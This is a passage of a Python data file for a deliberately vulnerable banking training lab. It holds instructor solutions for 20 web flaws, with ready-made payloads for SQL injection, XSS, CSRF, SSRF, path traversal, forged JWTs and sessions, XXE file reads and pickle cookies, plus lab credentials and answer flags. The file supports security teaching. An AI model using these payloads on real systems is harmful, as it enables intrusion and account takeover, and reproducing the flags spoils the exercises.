    "rate_limiting": "/login",
    "open_redirect": "/login?next=https://example.com",
    "xxe": "/statements",
    "insecure_deserialization": "/notifications",
    "business_logic_info_exposure": "/transfers",
}

for _obj in OBJECTIVES:
    _obj["target_path"] = LAB_TARGET_PATHS.get(_obj["slug"], "/")

OBJECTIVES_BY_SLUG = {obj["slug"]: obj for obj in OBJECTIVES}

INSTRUCTOR_SOLUTIONS = {
    "sql_injection": {
        "browser_steps": (
            "1. Open {BANK}/login in your browser.\n"
            "2. In Username type: admin' --   (note the single quote, space, then two hyphens).\n"
            "3. In Password type anything (e.g. 123) and click Sign In.\n"
            "4. You are logged in as Bank Administrator without knowing the password! Press F12 -> Console, type document.cookie and press Enter (or open Application -> Cookies) to read x_audit_note=FLAG{...}."
        ),
        "console_script": "fetch(\"{BANK_PATH}/login\", {method:\"POST\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"username=admin' --&password=123\"}).then(()=>console.log(\"Cookies:\", document.cookie));",
        "command": "curl -i -c cookies.txt -X POST \"{BANK}/login\" -d \"username=admin' --&password=123\"",
        "walkthrough": "The login SQL query concatenates username directly without parameters: SELECT * FROM users WHERE username='admin' --' AND password_hash='...'. The `--` turns the password check into a comment and returns the admin row; seeing the password hash mismatch, the server records FLAG{r0ck_sqli_auth_bypass_91a} in the x_audit_note cookie.",
        "flag": FLAGS["sql_injection"],
    },
    "idor": {
        "browser_steps": (
            "1. Sign in at {BANK}/login using customer credentials: arjun.mehta / Password@123.\n"
            "2. Click Accounts in the navigation menu and open Arjun's account ({BANK}/accounts/2).\n"
            "3. Click your browser address bar, change /accounts/2 to {BANK}/accounts/1 (Admin) or /accounts/3 (Neha Kapoor), and press Enter.\n"
            "4. Read the exposed compliance note showing FLAG{...} directly on the screen."
        ),
        "console_script": "fetch(\"{BANK_PATH}/accounts/1\").then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt \"{BANK}/accounts/1\"",
        "walkthrough": "GET /accounts/<id> checks only that you are signed in, never checking `AND user_id = current_user.id`. Changing the numeric ID reveals another user's private balance and FLAG{r0ck_idor_account_view_2b4}.",
        "flag": FLAGS["idor"],
    },
    "broken_access_control": {
        "browser_steps": (
            "1. Open any browser window (you don't even have to sign in).\n"
            "2. First visit {BANK}/admin to verify it blocks you with 403 Forbidden.\n"
            "3. Now open {BANK}/admin/audit-log directly in the address bar.\n"
            "4. Scroll to the bottom of the leaked user/MD5 hash dump to see FLAG{...}."
        ),
        "console_script": "fetch(\"{BANK_PATH}/admin/audit-log\").then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s \"{BANK}/admin/audit-log\"",
        "walkthrough": "The main `/admin` page checks `role == 'admin'`, but developers forgot to add that check on `/admin/audit-log`. Visiting it directly leaks all user credentials and FLAG{r0ck_missing_authz_check_7c1}.",
        "flag": FLAGS["broken_access_control"],
    },
    "privilege_escalation": {
        "browser_steps": (
            "1. Open the staff invite page directly in your browser: {BANK}/onboard/a91f7e2c\n"
            "2. Enter any new username (e.g. myadmin9) and password (e.g. Pass@1234) -- do NOT submit yet!\n"
            "3. Right-click the form -> Inspect (F12 Elements), locate <input type=\"hidden\" name=\"role\" value=\"support\">, double-click `support`, change it to `admin`, and press Enter.\n"
            "4. Click Create Staff Account! The page confirms `role: admin` and displays FLAG{...}."
        ),
        "console_script": "fetch(\"{BANK_PATH}/onboard/a91f7e2c\", {method:\"POST\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"username=esc_\"+Date.now()+\"&password=Pass@1234&role=admin\"}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -X POST \"{BANK}/onboard/a91f7e2c\" -d \"username=newadmin99&password=Pass@1234&role=admin\"",
        "walkthrough": "The invite token belongs to `intended_role = 'support'`, but POST /onboard/<token> blindly trusts `request.form['role']` from the client browser instead of ignoring the hidden field, printing FLAG{r0ck_onboard_role_trust_d93}.",
        "flag": FLAGS["privilege_escalation"],
    },
    "stored_xss": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 at {BANK}/login and click Support ({BANK}/support).\n"
            "2. Submit a ticket with Subject: Help and Message: <script>alert(1)</script>.\n"
            "3. In the SAME browser (so your sandbox session stays linked), click Logout ({BANK}/logout), then sign in as admin / Adm1n@2024.\n"
            "4. Open {BANK}/admin -- the admin ticket table renders raw HTML and prints FLAG{...} at the top."
        ),
        "console_script": "(async()=>{const f=(u,b)=>fetch(\"{BANK_PATH}\"+u,{method:\"POST\",headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"},body:b});await f(\"/login\",\"username=arjun.mehta&password=Password@123\");await f(\"/support\",\"subject=Help&body=%3Cscript%3Ealert(1)%3C/script%3E\");await f(\"/login\",\"username=admin&password=Adm1n@2024\");const h=await fetch(\"{BANK_PATH}/admin\").then(r=>r.text());console.log((h.match(/FLAG\\{[^}]+\\}/)||[])[0]);})();",
        "command": "curl -s -c b.txt -b b.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b b.txt -X POST \"{BANK}/support\" -d \"subject=Help&body=<script>alert(1)</script>\" && curl -s -c b.txt -b b.txt -X POST \"{BANK}/login\" -d \"username=admin&password=Adm1n@2024\" && curl -s -b b.txt \"{BANK}/admin\"",
        "walkthrough": "Ticket bodies are saved unescaped and rendered with Jinja's `|safe`. When an administrator views `/admin`, the stored `<script>` executes in admin context and reveals FLAG{r0ck_stored_xss_ticket_55e}.",
        "flag": FLAGS["stored_xss"],
    },
    "reflected_xss": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Transactions ({BANK}/transactions).\n"
            "2. Paste <script>alert(1)</script> into the search box and click Search (or visit {BANK}/transactions?q=%3Cscript%3Ealert(1)%3C/script%3E).\n"
            "3. Right-click the page -> View Page Source (Ctrl+U / Cmd+Opt+U) and search for `FLAG{` next to `Showing results for:`."
        ),
        "console_script": "fetch(\"{BANK_PATH}/transactions?q=%3Cscript%3Ealert(1)%3C/script%3E\").then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt \"{BANK}/transactions?q=%3Cscript%3Ealert(1)%3C/script%3E\"",
        "walkthrough": "`GET /transactions?q=...` wraps your raw search string inside `Markup()` without HTML escaping, reflecting `<script>` tags into the response along with HTML comment `<!-- FLAG{r0ck_reflected_xss_search_f12} -->`.",
        "flag": FLAGS["reflected_xss"],
    },
    "csrf": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Transfers ({BANK}/transfers).\n"
            "2. Notice the Send Money form has NO anti-CSRF token. Normal clicks send a same-origin Referer header, whereas an attacker's external form sends none.\n"
            "3. On any ROCK Bank page, press F12 -> Console and paste the 1-line Console snippet below (uses `referrerPolicy: 'no-referrer'` to simulate an off-site forged transfer of ₹5 to XXXX-XXXX-7788).\n"
            "4. Console prints FLAG{...} immediately -- zero Burp or external HTML file required!"
        ),
        "console_script": "fetch(\"{BANK_PATH}/transfers\", {method:\"POST\", referrerPolicy:\"no-referrer\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"to_account_number=XXXX-XXXX-7788&amount=5\"}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -X POST \"{BANK}/transfers\" -d \"to_account_number=XXXX-XXXX-7788&amount=5\"",
        "walkthrough": "Because `/transfers` validates neither a CSRF token nor a same-origin `Referer` header, any cross-origin POST completes the fund transfer using the victim's cookies and returns FLAG{r0ck_csrf_transfer_no_token_6a8}.",
        "flag": FLAGS["csrf"],
    },
    "ssrf": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and click Loans ({BANK}/loans).\n"
            "2. In the Credit Bureau Feed URL box, paste: http://127.0.0.1:5000/internal/credit-feed\n"
            "3. Click Check Eligibility.\n"
            "4. The bank server fetches its own private internal feed and prints FLAG{...} right on the page!"
        ),
        "console_script": "fetch(\"{BANK_PATH}/loans\", {method:\"POST\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"bureau_url=http://127.0.0.1:5000/internal/credit-feed\"}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -X POST \"{BANK}/loans\" -d \"bureau_url=http://127.0.0.1:5000/internal/credit-feed\"",
        "walkthrough": "`POST /loans` fetches the user-supplied `bureau_url` server-side without blocking loopback (`127.0.0.1` / `localhost`), exposing the internal `/internal/credit-feed` service and FLAG{r0ck_ssrf_credit_bureau_3d7}.",
        "flag": FLAGS["ssrf"],
    },
    "path_traversal": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Statements ({BANK}/statements).\n"
            "2. Click the download link for January 2026 (`jan_2026.txt`).\n"
            "3. In your browser address bar, edit `?file=jan_2026.txt` to `?file=../secrets_store/statement_archive.txt` and press Enter.\n"
            "4. The restricted archive file opens directly in your browser with FLAG{...}."
        ),
        "console_script": "fetch(\"{BANK_PATH}/statements/download?file=../secrets_store/statement_archive.txt\").then(r=>r.text()).then(t=>console.log(t));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt \"{BANK}/statements/download?file=../secrets_store/statement_archive.txt\"",
        "walkthrough": "`/statements/download` joins user input directly onto `statements/` without checking canonical containment (`../`), letting you read `secrets_store/statement_archive.txt` containing FLAG{r0ck_path_traversal_statement_c40}.",
        "flag": FLAGS["path_traversal"],
    },
    "weak_auth": {
        "browser_steps": (
            "1. Open {BANK}/robots.txt in your browser and notice `Disallow: /legacy`.\n"
            "2. Visit {BANK}/legacy/users-export directly in your address bar.\n"
            "3. Inspect the unauthenticated CSV leak showing unsalted MD5 password hashes and FLAG{...} at the bottom."
        ),
        "console_script": "fetch(\"{BANK_PATH}/legacy/users-export\").then(r=>r.text()).then(t=>console.log(t));",
        "command": "curl -s \"{BANK}/robots.txt\" && curl -s \"{BANK}/legacy/users-export\"",
        "walkthrough": "Sensitive internal paths listed in `robots.txt` are publicly readable. Fetching `/legacy/users-export` exposes unsalted 32-char MD5 hashes alongside `# FLAG{r0ck_unsalted_md5_hashes_9e2}`.",
        "flag": FLAGS["weak_auth"],
    },
    "session_mgmt": {
        "browser_steps": (
            "1. Open ROCK Bank ({BANK}/) and press F12 -> Console (note: `session` cookies are unsigned Base64 text, where `YWRtaW46YWRtaW4=` decodes to `admin:admin`).\n"
            "2. Paste the Console snippet below (or in F12 -> Application -> Cookies, edit `session` to `YWRtaW46YWRtaW4=`) and navigate to {BANK}/admin.\n"
            "3. ROCK Bank accepts your forged cookie without signature checks and displays `Session audit: FLAG{...}`."
        ),
        "console_script": "document.cookie=\"session=\"+btoa(\"admin:admin\")+\"; path={BANK_PATH or '/'}\"; location.href=\"{BANK_PATH}/admin\";",
        "command": "curl -s -b \"session=YWRtaW46YWRtaW4=\" \"{BANK}/admin\"",
        "walkthrough": "Because the `session` cookie has no HMAC/Cryptographic signature, encoding `admin:admin` to Base64 (`YWRtaW46YWRtaW4=`) lets anyone impersonate admin on `/admin` and collect FLAG{r0ck_forgeable_session_b61}.",
        "flag": FLAGS["session_mgmt"],
    },
    "jwt_weakness": {
        "browser_steps": (
            "1. The mobile banking API (`/api/mobile/me`) accepts `alg: \"none\"` unsigned tokens AND uses guessable secret `rb_m0bile_2024`.\n"
            "2. Open any ROCK Bank tab ({BANK}/), press F12 -> Console, and paste the 1-line Console snippet below.\n"
            "3. It builds a forged `alg: none` admin JWT directly in browser JavaScript, calls `{BANK_PATH}/api/mobile/me`, and logs `{ vault: \"FLAG{...}\" }` immediately! (No Python or jwt.io needed!)"
        ),
        "console_script": "const b=o=>btoa(JSON.stringify(o)).replace(/=+$/,\"\").replace(/\\+/g,\"-\").replace(/\\//g,\"_\"); fetch(\"{BANK_PATH}/api/mobile/me\",{headers:{Authorization:\"Bearer \"+b({alg:\"none\",typ:\"JWT\"})+\".\"+b({username:\"admin\",role:\"admin\"})+\".\"}}).then(r=>r.json()).then(d=>console.log(d));",
        "command": "curl -s -H \"Authorization: Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6ImFkbWluIiwicm9sZSI6ImFkbWluIn0.\" \"{BANK}/api/mobile/me\"",
        "walkthrough": "Accepting `alg: none` skips signature verification completely (and `rb_m0bile_2024` is crackable via dictionary attack). Forging `role: admin` returns `vault: FLAG{r0ck_jwt_weak_secret_alg_none_1f8}`.",
        "flag": FLAGS["jwt_weakness"],
    },
    "mass_assignment": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 (or register a fresh user at {BANK}/register) and open Profile ({BANK}/profile).\n"
            "2. Right-click Save Profile -> Inspect (F12 Elements), locate `<input type=\"hidden\" name=\"is_premium\" value=\"0\">` inside the form, change `0` to `1`, and press Enter.\n"
            "3. Click Save Profile. The page reloads with Premium Status active and prints FLAG{...}."
        ),
        "console_script": "fetch(\"{BANK_PATH}/profile\", {method:\"POST\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"display_name=Arjun&bio=upgraded&is_premium=1&daily_limit=999999\"}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -X POST \"{BANK}/profile\" -d \"display_name=Arjun&bio=hi&is_premium=1&daily_limit=999999\" && curl -s -b c.txt \"{BANK}/profile\"",
        "walkthrough": "`POST /profile` (and `/register`) binds client-submitted hidden fields `is_premium` and `daily_limit` straight to SQLite without an allow-list, elevating privileges and displaying FLAG{r0ck_mass_assign_premium_77d}.",
        "flag": FLAGS["mass_assignment"],
    },
    "insecure_upload": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Cards & Disputes ({BANK}/cards).\n"
            "2. Because browsers strip `../` from normal file pickers, press F12 -> Console on the Bank tab (or rename `filename` in Burp Proxy) and paste the 1-line Console snippet below.\n"
            "3. It uploads a multipart file named `../escaped.txt` to `{BANK_PATH}/cards` and prints FLAG{...}."
        ),
        "console_script": "const fd=new FormData(); fd.append(\"proof\", new Blob([\"evidence\"],{type:\"text/plain\"}), \"../escaped.txt\"); fetch(\"{BANK_PATH}/cards\",{method:\"POST\",body:fd}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "echo proof > sample.txt && curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -F \"proof=@sample.txt;filename=../escaped.txt\" \"{BANK}/cards\"",
        "walkthrough": "`POST /cards` accepts `f.filename` verbatim without sanitizing via `secure_filename()` / `os.path.basename()`, allowing path traversal filenames like `../escaped.txt` and returning FLAG{r0ck_upload_traversal_dispute_a05}.",
        "flag": FLAGS["insecure_upload"],
    },
    "race_condition": {
        "browser_steps": (
            "1. Register a fresh bank account at {BANK}/register (e.g. `racer99` / `Pass@1234`, or sign in as `neha.kapoor` / `Password@456`) so `WELCOME100` cashback hasn't been claimed on your account yet.\n"
            "2. Sign in and visit {BANK}/dashboard.\n"
            "3. Press F12 -> Console and paste the 1-line `Promise.all(...)` snippet below to hit `{BANK_PATH}/redeem-cashback` twice in parallel inside the 0.4s race window.\n"
            "4. Console prints your updated cookies with `x_audit_note=FLAG{...}`!"
        ),
        "console_script": "await Promise.all([fetch(\"{BANK_PATH}/redeem-cashback\",{method:\"POST\"}), fetch(\"{BANK_PATH}/redeem-cashback\",{method:\"POST\"})]); console.log(\"Cookies:\", document.cookie);",
        "command": "curl -s -c c.txt -X POST \"{BANK}/register\" -d \"username=racer88&password=Pass@1234\" && curl -s -c c.txt -b c.txt -X POST \"{BANK}/login\" -d \"username=racer88&password=Pass@1234\" && python -c \"import concurrent.futures, subprocess; concurrent.futures.ThreadPoolExecutor().map(lambda _: subprocess.run(['curl','-s','-i','-b','c.txt','-X','POST','{BANK}/redeem-cashback']), [1,2])\"",
        "walkthrough": "Between checking `SELECT 1 FROM redeemed` and inserting the row, `time.sleep(0.4)` creates a Time-Of-Check to Time-Of-Use (TOCTOU) window. Parallel POSTs double-credit ₹100 and set cookie `x_audit_note=FLAG{r0ck_race_cashback_double_9b3}`.",
        "flag": FLAGS["race_condition"],
    },
    "rate_limiting": {
        "browser_steps": (
            "1. Open ROCK Bank Login ({BANK}/login).\n"
            "2. Submit wrong passwords for `arjun.mehta` 10+ times in under 60 seconds (manually click Sign In with wrong passwords, OR paste the 1-line loop into `F12 -> Console`).\n"
            "3. Notice zero CAPTCHA or account lockout occurs, and the login error banner reveals FLAG{...} on the 10th attempt!"
        ),
        "console_script": "for(let i=1;i<=11;i++){const h=await fetch(\"{BANK_PATH}/login\",{method:\"POST\",headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"},body:\"username=arjun.mehta&password=wrong\"+i}).then(r=>r.text());const m=h.match(/FLAG\\{[^}]+\\}/);if(m){console.log(m[0]);break;}}",
        "command": "python -c \"import urllib.request, urllib.parse, re; [print(re.findall(r'FLAG\\{[^}]+\\}', urllib.request.urlopen('{BANK}/login', urllib.parse.urlencode({'username':'arjun.mehta','password':f'bad{i}'}).encode()).read().decode())) for i in range(11)]\"",
        "walkthrough": "`POST /login` counts failed attempts only for scoring — it never rate-limits, adds delays, or locks out brute-force traffic, printing FLAG{r0ck_no_throttle_brute_force_e61} once 10 failures occur within 60 seconds.",
        "flag": FLAGS["rate_limiting"],
    },
    "open_redirect": {
        "browser_steps": (
            "1. Open {BANK}/login?next=https://evil.example.com in your browser.\n"
            "2. Before submitting, press F12 -> Network tab and tick **Preserve log**.\n"
            "3. Sign in as arjun.mehta / Password@123. Your browser redirects off-site to `https://evil.example.com`.\n"
            "4. In DevTools Network list, click the 302 `login?next=...` entry -> **Response Headers** -> read `X-Redirect-Audit: FLAG{...}` (or run the 1-line `curl -i` command below)."
        ),
        "console_script": "// Browsers hide headers on cross-origin 302 redirects from fetch(). Use DevTools Network -> tick 'Preserve log' -> log in at {BANK_PATH}/login?next=https://evil.example.com -> check 302 Response Header 'X-Redirect-Audit' (or run the curl command below).",
        "command": "curl -i -X POST \"{BANK}/login?next=https://evil.example.com\" -d \"username=arjun.mehta&password=Password@123\"",
        "walkthrough": "`/login` passes the `?next=` parameter directly to `redirect(dest)` without verifying same-host ownership, issuing a `302` off-site redirect carrying header `X-Redirect-Audit: FLAG{r0ck_open_redirect_next_param_44c}`.",
        "flag": FLAGS["open_redirect"],
    },
    "xxe": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Statements ({BANK}/statements).\n"
            "2. Scroll to **Import XML Statement** and paste this exact XML payload:\n"
            "   <!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///secrets_store/xxe_only.txt\">]><foo>&xxe;</foo>\n"
            "3. Click Import XML Statement. The resolved file content prints FLAG{...} on screen!"
        ),
        "console_script": "fetch(\"{BANK_PATH}/statements/import\",{method:\"POST\",headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"},body:\"xml=\"+encodeURIComponent('<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///secrets_store/xxe_only.txt\">]><foo>&xxe;</foo>')}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -X POST \"{BANK}/statements/import\" --data-urlencode \"xml=<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///secrets_store/xxe_only.txt'>]><foo>&xxe;</foo>\"",
        "walkthrough": "`/statements/import` parses XML with `lxml.etree.XMLParser(resolve_entities=True)`, allowing DOCTYPE external entities to read `secrets_store/xxe_only.txt` and output FLAG{r0ck_xxe_statement_import_7aa}.",
        "flag": FLAGS["xxe"],
    },
    "insecure_deserialization": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and visit Notifications ({BANK}/notifications).\n"
            "2. Press F12 -> Console and paste the 1-line snippet below (it sets cookie `notif_prefs` to Base64 of `pickle.dumps('pwned')`: `gAWVCQAAAAAAAACMBXB3bmVklC4=` and reloads).\n"
            "3. On reload, the server unpickles the tampered cookie instead of a settings dict and displays FLAG{...} right on the page!"
        ),
        "console_script": "document.cookie=\"notif_prefs=gAWVCQAAAAAAAACMBXB3bmVklC4=; path={BANK_PATH or '/'}\"; location.reload();",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -b \"notif_prefs=gAWVCQAAAAAAAACMBXB3bmVklC4=\" \"{BANK}/notifications\"",
        "walkthrough": "`/notifications` deserializes cookie `notif_prefs` with Python `pickle` without signature checks or JSON schema enforcement. Sending a tampered pickle payload (`gAWVCQAAAAAAAACMBXB3bmVklC4=`) triggers detection and prints FLAG{r0ck_pickle_notif_prefs_rce_2d9}.",
        "flag": FLAGS["insecure_deserialization"],
    },
    "business_logic_info_exposure": {
        "browser_steps": (
            "1. Sign in as arjun.mehta / Password@123 and open Send Money ({BANK}/transfers).\n"
            "2. Enter destination account: XXXX-XXXX-7788\n"
            "3. Enter a negative transfer amount: -50   and click Send Transfer.\n"
            "4. Your balance increases instead of decreasing, and the confirmation banner prints FLAG{...}! (Also exposed at {BANK}/legacy/users-export.)"
        ),
        "console_script": "fetch(\"{BANK_PATH}/transfers\", {method:\"POST\", headers:{\"Content-Type\":\"application/x-www-form-urlencoded\"}, body:\"to_account_number=XXXX-XXXX-7788&amount=-50\"}).then(r=>r.text()).then(t=>console.log((t.match(/FLAG\\{[^}]+\\}/)||[])[0]));",
        "command": "curl -s -c c.txt -X POST \"{BANK}/login\" -d \"username=arjun.mehta&password=Password@123\" && curl -s -b c.txt -X POST \"{BANK}/transfers\" -d \"to_account_number=XXXX-XXXX-7788&amount=-50\"",
        "walkthrough": "`POST /transfers` checks `amount > balance` but never enforces `amount > 0`. Subtracting `-50` from your account credits your own balance while debiting Neha Kapoor, displaying FLAG{r0ck_negative_transfer_and_backup_leak_5f0}.",
        "flag": FLAGS["business_logic_info_exposure"],
    },
}

LAB_SOLUTIONS = INSTRUCTOR_SOLUTIONS


CAREER_PATHS = [
    {
        "slug": "soc-analyst",
        "title": "SOC Analyst",
        "difficulty": "Beginner",
        "description": "Detect credential attacks, monitor legacy exposures, triage stored client-side payloads, and audit broken authorization logs.",
        "estimated_hours": 6,
        "modules": [
            "rate_limiting",
            "weak_auth",
            "broken_access_control",
            "stored_xss",
            "reflected_xss",
            "open_redirect",
            "session_mgmt",
        ],
    },
    {
        "slug": "junior-penetration-tester",
        "title": "Junior Penetration Tester",
        "difficulty": "Intermediate",
        "description": "Conduct full-scope retail bank assessments across injection, IDOR, privilege escalation, SSRF, path traversal, and file uploads.",
        "estimated_hours": 10,
        "modules": [
            "sql_injection",
            "idor",
            "privilege_escalation",
            "csrf",
            "ssrf",
            "path_traversal",
            "insecure_upload",
            "jwt_weakness",
            "xxe",
            "insecure_deserialization",
        ],
    },
    {
        "slug": "junior-defense-specialist",
        "title": "Junior Defense Specialist",
        "difficulty": "Intermediate",
        "description": "Harden trust boundaries, eliminate mass assignment, enforce positive monetary invariants, and close concurrency & parser exposures.",
        "estimated_hours": 8,
        "modules": [
            "session_mgmt",
            "csrf",
            "mass_assignment",
            "business_logic_info_exposure",
            "race_condition",
            "rate_limiting",
            "open_redirect",
            "xxe",
        ],
    },
    {
        "slug": "app-api-security-engineer",
        "title": "Application & API Security Engineer",
        "difficulty": "Advanced",
        "description": "Master deep architectural flaws in JWT validation, Python pickle deserialization, XML parsers, TOCTOU races, and business logic.",
        "estimated_hours": 9,
        "modules": [
            "jwt_weakness",
            "mass_assignment",
            "race_condition",
            "insecure_deserialization",
            "xxe",
            "ssrf",
            "business_logic_info_exposure",
        ],
    },
]

CAREER_PATHS_BY_SLUG = {p["slug"]: p for p in CAREER_PATHS}


ACHIEVEMENTS = [
    {
        "slug": "first_blood",
        "title": "First Blood",
        "description": "Verify your first vulnerability flag in ROCK BANK LAB.",
        "category": "Milestone",
        "points_bonus": 50,
    },
    {
        "slug": "injection_specialist",
        "title": "Injection & Parser Specialist",
        "description": "Complete all 4 objectives in Injection & Parsing (SQLi, XXE, Stored XSS, Reflected XSS or SQLi+XXE).",
        "category": "Domain",
        "points_bonus": 100,
    },
    {
        "slug": "access_breaker",
        "title": "Access Control Auditor",
        "description": "Complete all 5 Access Control & Authentication labs.",
        "category": "Domain",
        "points_bonus": 100,
    },
    {
        "slug": "client_defender",
        "title": "Client-Side & Redirect Defender",
        "description": "Complete all 4 Client-Side & Redirect labs (Stored XSS, Reflected XSS, CSRF, Open Redirect).",
        "category": "Domain",
        "points_bonus": 100,
    },
    {
        "slug": "server_hunter",
        "title": "Server-Side Hunter",
        "description": "Complete all 4 Server-Side & File Handling labs (SSRF, Path Traversal, Insecure Upload, Deserialization).",
        "category": "Domain",
        "points_bonus": 150,
    },
    {
        "slug": "api_logic_pro",
        "title": "API & Concurrency Strategist",
        "description": "Complete all 4 API, Business Logic & Concurrency labs (JWT, Mass Assignment, Race Condition, Business Logic).",
        "category": "Domain",
        "points_bonus": 150,
    },
    {
        "slug": "halfway_analyst",
        "title": "Halfway Security Analyst",
        "description": "Complete at least 10 of the 20 vulnerability objectives.",
        "category": "Milestone",
        "points_bonus": 150,
    },
    {
        "slug": "master_auditor",
        "title": "ROCK Bank Master Auditor",
        "description": "Complete all 20 vulnerability objectives in ROCK BANK LAB.",
        "category": "Mastery",
        "points_bonus": 300,
    },
]

ACHIEVEMENTS_BY_SLUG = {a["slug"]: a for a in ACHIEVEMENTS}


CTF_EVENTS = [
    {
        "slug": "vault-breach-sprint",
        "title": "Vault Breach Sprint",
        "status": "Active",
        "difficulty": "Beginner",
        "summary": "Fast-track offensive reconnaissance & authentication challenge targeting ROCK Bank entry points.",
        "objectives": ["sql_injection", "idor", "broken_access_control", "weak_auth", "rate_limiting"],
    },
    {
        "slug": "client-trust-hijack",
        "title": "Client Trust & Session Hijack",
        "status": "Active",
        "difficulty": "Intermediate",
        "summary": "Exploit browser trust, cookie encoding, and redirect flows across retail banking workflows.",
        "objectives": ["stored_xss", "reflected_xss", "csrf", "session_mgmt", "open_redirect"],
    },
    {
        "slug": "core-ledger-deep-dive",
        "title": "Core Ledger Deep Dive",
        "status": "Active",
        "difficulty": "Advanced",
        "summary": "High-impact server-side exploitation covering SSRF, XXE, pickle RCE, JWT forgery, and TOCTOU cashback races.",
        "objectives": ["ssrf", "xxe", "insecure_deserialization", "jwt_weakness", "race_condition"],
    },
]

